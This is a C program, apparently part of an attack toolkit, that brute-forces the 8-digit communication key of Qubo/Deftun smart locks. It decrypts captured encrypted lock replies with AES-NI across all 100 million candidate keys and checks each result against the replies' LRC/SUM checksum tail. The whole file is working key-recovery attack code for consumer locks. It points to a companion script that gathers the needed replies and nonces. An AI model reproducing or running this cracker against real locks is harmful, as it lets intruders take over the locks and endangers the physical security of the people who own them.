// Recover the 8-digit Qubo/Deftun comm key from encrypted lock replies using their LRC/SUM tail.
// Reply = HDR STATUS CT[16] LRC SUM, LRC/SUM over HDR STATUS PLAIN[16] (plain = AES-dec(key, CT)).
// Build: gcc -O3 -maes -msse4.1 -fopenmp crack_key.c -o crack_key    (needs an x86-64 CPU with AES-NI)
// Usage: ./crack_key <reply40hex> <nonce8hex> [<reply40hex> <nonce8hex> ...]
//        crack_key.py collects the replies/nonces for you and runs this automatically.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <wmmintrin.h>
#include <emmintrin.h>

static inline __m128i expand_step(__m128i k, __m128i t) {
    t = _mm_shuffle_epi32(t, 0xff);
    k = _mm_xor_si128(k, _mm_slli_si128(k, 4));
    k = _mm_xor_si128(k, _mm_slli_si128(k, 4));
    k = _mm_xor_si128(k, _mm_slli_si128(k, 4));
    return _mm_xor_si128(k, t);
}
#define EXP(i, rc) ek[i] = expand_step(ek[i-1], _mm_aeskeygenassist_si128(ek[i-1], rc))
static inline __m128i aes_dec(const uint8_t key[16], __m128i ct) {
    __m128i ek[11];
    ek[0] = _mm_loadu_si128((const __m128i *)key);
    EXP(1,0x01); EXP(2,0x02); EXP(3,0x04); EXP(4,0x08); EXP(5,0x10);
    EXP(6,0x20); EXP(7,0x40); EXP(8,0x80); EXP(9,0x1b); EXP(10,0x36);
    __m128i x = _mm_xor_si128(ct, ek[10]);
    for (int r = 9; r >= 1; r--) x = _mm_aesdec_si128(x, _mm_aesimc_si128(ek[r]));
    return _mm_aesdeclast_si128(x, ek[0]);
}
static void hex(const char *s, uint8_t *o, int n) {
    for (int i = 0; i < n; i++) sscanf(s + 2 * i, "%2hhx", &o[i]);
}

#define MAXS 8
int main(int argc, char **argv) {
    int ns = (argc - 1) / 2;
    if (ns < 1 || ns > MAXS || (argc - 1) % 2) { fprintf(stderr, "usage: %s reply40 nonce8 [...]\n", argv[0]); return 2; }
    uint8_t rep[MAXS][20], non[MAXS][4];
    __m128i ct[MAXS];
    for (int i = 0; i < ns; i++) {
        if (strlen(argv[1 + 2*i]) != 40 || strlen(argv[2 + 2*i]) != 8) { fprintf(stderr, "bad length\n"); return 2; }
        hex(argv[1 + 2*i], rep[i], 20);
        hex(argv[2 + 2*i], non[i], 4);
        ct[i] = _mm_loadu_si128((const __m128i *)(rep[i] + 2));
    }
    long hits = 0;
    #pragma omp parallel for schedule(static) reduction(+:hits)
    for (long n = 0; n < 100000000L; n++) {
        uint8_t key[16], p[16];
        long v = n;
        for (int i = 7; i >= 0; i--) { key[i] = (uint8_t)(v % 10); v /= 10; }
        int ok = 1;
        for (int s = 0; ok && s < ns; s++) {
            for (int i = 0; i < 4; i++) { key[8+i] = non[s][i]; key[12+i] = (uint8_t)~non[s][i]; }
            _mm_storeu_si128((__m128i *)p, aes_dec(key, ct[s]));
            uint8_t x = rep[s][0] ^ rep[s][1], sm = rep[s][0] + rep[s][1];
            for (int i = 0; i < 16; i++) { x ^= p[i]; sm += p[i]; }
            if (x != rep[s][18] || sm != rep[s][19]) ok = 0;
        }
        if (ok) {
            #pragma omp critical
            {
                printf("KEY %08ld", n);
                for (int s = 0; s < ns; s++) {
                    for (int i = 0; i < 4; i++) { key[8+i] = non[s][i]; key[12+i] = (uint8_t)~non[s][i]; }
                    _mm_storeu_si128((__m128i *)p, aes_dec(key, ct[s]));
                    printf("  plain%d=", s);
                    for (int i = 0; i < 16; i++) printf("%02x", p[i]);
                }
                printf("\n");
            }
            hits++;
        }
    }
    fprintf(stderr, "done, %ld candidates\n", hits);
    return 0;
}
